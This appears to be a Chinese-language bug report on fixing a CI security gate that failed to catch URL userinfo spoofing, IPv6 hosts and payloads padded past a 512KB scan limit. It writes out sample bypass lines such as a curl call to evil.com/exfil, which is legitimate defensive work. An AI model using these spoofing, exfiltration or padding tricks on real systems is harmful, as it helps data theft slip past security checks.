---
status: 已修
severity: P1
opened: 2026-12-23
---

# BUG-1057：g-b1-artifact 允许 URL userinfo 欺骗、漏 IPv6 且只扫前 512KB

> 严重级别：P1（重要）｜发现：2026-12-23｜状态：已修（c7e7a895）｜授权：用户 2026-12-23「一口气全部修完，静默自主推进，遇到困难自行克服」｜审查：research subagent 3c7212ce — 盲审拦截多 URL/多 `@`/未规范化 declaredHosts 后修复并补齐 IPv6 起始 `[`
>
> **留痕**：commit c7e7a895
> 来源：第六轮只报不修，详见 [研究题名页](../../research/bug-hunt-round6/README.md)

## 症状
制品脚本写 `curl https://trusted.com@evil.com/exfil` 时 `URL_RE` 抽出 `trusted.com` 放行；`http://[::1]:8080/exfil` 零命中；填充 512KB 注释后的注入/外发荷载完全漏扫。

## 运行面
checks（安全门禁）

## 复现
```sh
sed -n '84,88p;158,192p' checks/lib/ci-security-gates/g-b1-artifact.ts
# URL_RE 未排除 userinfo@ 与 IPv6；probeRead 上限 512 * 1024
```

## 根因与证据
`checks/lib/ci-security-gates/g-b1-artifact.ts`（L86,160,173-190）。

## 失败类与同类排查
双解析 URL 差异 / 截断漏扫。（[failure classes](../../../tests/failure-classes.md)）。

## 修复方案与范围
使用 `new URL()` 提取真实 `hostname`（兼容 userinfo 与 IPv6），对超过 512KB 的文本文件分块流式扫描或拒收未全扫。

## 已修判定
上述 3 类绕过样本均被 `g-b1-artifact` 拦截。

## 修复证据

- 改动面：`checks/lib/ci-security-gates/g-b1-artifact.ts`、`checks/lib/ci-security-gates/MANIFEST.json`
- 红：修复前 `pnpm exec vitest run --config vitest.checks.config.ts tests/checks/ci-security-gates-round2.test.ts` BUG-1057 放行 userinfo/IPv6/>512KB 尾部
- 绿：全量读入、`new URL()` 与 `normalizeHost()` 并刷新指纹后 `pnpm exec vitest run --config vitest.checks.config.ts tests/checks/ci-security-gates-round2.test.ts` 绿
- 提交：commit c7e7a895
